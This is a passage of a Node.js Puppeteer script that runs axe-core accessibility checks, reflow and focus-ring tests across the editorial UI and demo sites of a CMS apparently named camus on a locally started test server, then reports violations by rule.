      const hasAxe = await frame.evaluate(() => typeof window.axe !== 'undefined');
      if (!hasAxe) await frame.addScriptTag({ content: axe.source });
    }
    out[scheme] = await page.evaluate(async (tags) => {
      const result = await window.axe.run(document, { runOnly: { type: 'tag', values: tags }, resultTypes: [] });
      return result.violations.map((violation) => ({
        rule: violation.id,
        impact: violation.impact,
        help: violation.help,
        targets: violation.nodes.map((node) => node.target.join(' ')),
        summary: violation.nodes[0] ? violation.nodes[0].failureSummary : '',
      }));
    }, TAGS);
  }
  await page.emulateMediaFeatures([{ name: 'prefers-color-scheme', value: 'light' }]);
  return out;
}

// report prints the violations of one view and counts them into totals (rule → views).
function report(name, found, totals) {
  const lines = [];
  for (const [scheme, violations] of Object.entries(found)) {
    for (const violation of violations) {
      if (scheme === 'dark' && found.light.some((light) => sameViolation(light, violation))) continue;
      const where = violation.targets.slice(0, 4).join(', ') + (violation.targets.length > 4 ? ', …' : '');
      const only = scheme === 'dark' && violation.rule === 'color-contrast' ? ' (dark)' : '';
      lines.push(`  ${violation.rule}${only} [${violation.impact}] ${violation.help}: ${where}`);
      if (violation.rule === 'color-contrast' && violation.summary) {
        lines.push('    ' + violation.summary.split('\n').slice(1, 2).join(' ').trim());
      }
      const views = totals.get(violation.rule) || new Set();
      views.add(name);
      totals.set(violation.rule, views);
    }
  }
  console.log(lines.length ? `✗ ${name}\n${lines.join('\n')}` : `✓ ${name}`);
  return lines.length;
}

// sameViolation: two violations break the same rule at the same elements, as in the light and the dark colors.
function sameViolation(x, y) {
  return x.rule === y.rule && x.targets.join('|') === y.targets.join('|');
}

// openPage opens a tab of this width whose pages let axe in: the policy of the editorial UI admits no script it does
// not name.
async function openPage(browser, width) {
  const page = await browser.newPage();
  await page.setBypassCSP(true);
  await page.setViewport({ width, height: 900 });
  return page;
}

// EDITORIAL_WIDTH: the width of the window the views of the editorial UI are checked in, unless a view names another.
const EDITORIAL_WIDTH = 1400;

// overflow finds what sticks out of the window on the right, which the rule "Reflow" of WCAG 2.1 (1.4.10) forbids: a
// person with a phone or a magnified page would have to scroll sideways to read each line. It finds as well a table
// that slides sideways in its box (.table-scroll), which hides the end of its rows, mostly their buttons, until one
// scrolls: the UI folds such a table (app.js, watchFold), and only the list of the content scrolls, which must fit as
// well. Its answer has the shape of the violations axe finds.
async function overflow(page) {
  return page.evaluate(() => {
    const width = document.documentElement.clientWidth;
    const name = (el) => el.tagName.toLowerCase() + [...el.classList].map((c) => '.' + c).join('');
    const found = [];
    if (document.documentElement.scrollWidth > width) {
      const sticksOut = (el) => el.getBoundingClientRect().right > width + 1;
      const outermost = [...document.querySelectorAll('body *')].filter(
        (el) =>
          sticksOut(el) && !(el.parentElement && el.parentElement !== document.body && sticksOut(el.parentElement)),
      );
      found.push({
        rule: 'reflow',
        impact: 'serious',
        help: `The page is ${document.documentElement.scrollWidth - width} pixels wider than a window ${width} wide`,
        targets: outermost.map(name),
        summary: '',
      });
    }
    // a table in a closed <details> keeps its size without being drawn: it is not seen, nor checked
    const sliding = [...document.querySelectorAll('.table-scroll')].filter(
      (box) => box.scrollWidth > box.clientWidth + 1 && box.checkVisibility({ contentVisibilityAuto: true }),
    );
    if (sliding.length)
      found.push({
        rule: 'table-slides',
        impact: 'moderate',
        help: 'A table is wider than its box and slides sideways, the end of its rows out of sight',
        targets: sliding.map((box) => name(box.querySelector('table')) + ` (${box.scrollWidth - box.clientWidth}px)`),
        summary: '',
      });
    return found;
  });
}

// focusFrame finds a focus ring around the whole content. The UI gives <main> the focus at every view, for a screen
// reader to start there; it is no control, and Safari, which counts that focus as visible after a tap, drew a frame
// around the content, whose edge showed in the middle of a page pushed sideways. Chrome counts it so only after a key,
// so the check forces the state. Its answer has the shape of the violations axe finds.
async function focusFrame(page) {
  const client = await page.createCDPSession();
  try {
    const { root } = await client.send('DOM.getDocument');
    const { nodeId } = await client.send('DOM.querySelector', { nodeId: root.nodeId, selector: 'main' });
    await client.send('CSS.enable');
    await client.send('CSS.forcePseudoState', { nodeId, forcedPseudoClasses: ['focus', 'focus-visible'] });
    const outline = await page.evaluate(() => getComputedStyle(document.querySelector('main')).outlineStyle);
    await client.send('CSS.forcePseudoState', { nodeId, forcedPseudoClasses: [] });
    if (outline === 'none') return [];
    return [
      {
        rule: 'focus-frame',
        impact: 'moderate',
        help: 'The content draws a focus ring around it when the UI gives it the focus at a view',
        targets: ['main'],
        summary: '',
      },
    ];
  } finally {
    await client.detach();
  }
}

// checkEditorial checks every view of the editorial UI that is wanted, with the dialog of the view open where it
// names one; it returns the number of views with barriers.
async function checkEditorial(browser, base, wanted, totals) {
  let failed = 0;
  let framed = false;
  const page = await openPage(browser, EDITORIAL_WIDTH);
  await page.goto(base + '/_camus/ui/', { waitUntil: 'networkidle0' });
  for (const view of VIEWS.filter((entry) => wanted(entry.name))) {
    if (view.width) await page.setViewport({ width: view.width, height: view.height || 900 });
    if (view.url) {
      await page.goto(base + view.url, { waitUntil: 'networkidle0' });
      await page.waitForSelector(view.ready, { timeout: 15000 });
    } else {
      if (!page.url().startsWith(base + '/_camus/ui/'))
        await page.goto(base + '/_camus/ui/', { waitUntil: 'networkidle0' });
      await page.evaluate((hash) => {
        document.querySelectorAll('.overlay').forEach((overlay) => overlay.remove());
        location.hash = hash;
      }, view.hash);
      const id = view.hash.match(/^#\/(\w+)/)[1];
      await page.waitForSelector(`.view[data-view="${id}"]`, { timeout: 15000 });
    }
    await settle(page);
    if (view.click) {
      let missing = '';
      for (const selector of [].concat(view.click)) {
        // one in a dialog that the button before it opens may take a moment
        const button = await page.waitForSelector(selector, { timeout: 5000 }).catch(() => null);
        if (!button) {
          missing = selector;
          break;
        }
        await button.click();
      }
      if (missing) {
        console.log(`? ${view.name}: there is no ${missing}`);
        continue;
      }
      await page.waitForSelector('[role="dialog"]', { timeout: 5000 }).catch(() => {});
      await settle(page);
    }
    const found = await check(page);
    if (view.width) found.light.push(...(await overflow(page)));
    // the same <main> in every view of the UI (a page that is edited directly has the one of its theme): once is enough
    if (!framed && !view.url) {
      found.light.push(...(await focusFrame(page)));
      framed = true;
    }
    if (report('editorial ' + view.name, found, totals)) failed++;
    await page.keyboard.press('Escape');
    if (view.width) await page.setViewport({ width: EDITORIAL_WIDTH, height: 900 });
  }
  await page.close();
  return failed;
}

// checkSites checks the start page of every demo site that is wanted, the pages its navigation leads to (at most
// PAGES) and its not-found page (with the search where the site has one), in the preview without the tools of the
// editor; it returns the number of pages with barriers.
async function checkSites(browser, base, wanted, totals) {
  let failed = 0;
  const page = await openPage(browser, 1280);
  for (const site of SITES.filter(wanted)) {
    const prefix = `/_camus/preview/${site}/`;
    await page.goto(base + prefix + '?camus-view=plain', { waitUntil: 'networkidle0' });
    const links = await page.evaluate(
      (start) =>
        [...document.querySelectorAll('nav a[href], header a[href]')]
          .map((link) => new URL(link.getAttribute('href'), location.href))
          .filter((address) => address.pathname.startsWith(start) && !/\.\w+$/.test(address.pathname))
          .map((address) => address.pathname),
      prefix,
    );
    const pages = [...[...new Set([prefix, ...links])].slice(0, PAGES), prefix + 'no-such-page'];
    for (const address of pages) {
      await page.goto(base + address + '?camus-view=plain', { waitUntil: 'networkidle0' });
      await settle(page);
      if (report(`${site} ${address.slice(prefix.length - 1)}`, await check(page), totals)) failed++;
    }
  }
  await page.close();
  return failed;
}

// main checks what the words of the command line name, or everything, and prints the rules broken by how many views
// break them.
async function main() {
  if (!fs.existsSync(BIN)) throw new Error('there is no ' + BIN + ': go build -o camus ./cmd/camus');
  const words = process.argv.slice(2);
  const wanted = (name) => !words.length || words.some((word) => name.includes(word));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'camus-a11y-'));
  let server = null;
  let browser = null;
  try {
    staged(dir);
    server = await startServer(dir);
    await commentOnPage(server.base);
    browser = await puppeteer.launch({ executablePath: chrome(), headless: true, args: ['--lang=en-US'] });
    const totals = new Map();
    const failed =
      (await checkEditorial(browser, server.base, wanted, totals)) +
      (await checkSites(browser, server.base, wanted, totals));
    if (totals.size) {
      console.log('\nRules broken, by the number of views:');
      const byCount = [...totals].sort((x, y) => y[1].size - x[1].size);
      for (const [rule, views] of byCount) console.log(`  ${rule}: ${views.size}`);
    }
    console.log(failed ? `\n${failed} views with barriers` : '\nNo barriers found');
    process.exitCode = failed ? 1 : 0;
  } finally {
    if (browser) await browser.close();
    if (server) server.stop();
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 2;
});
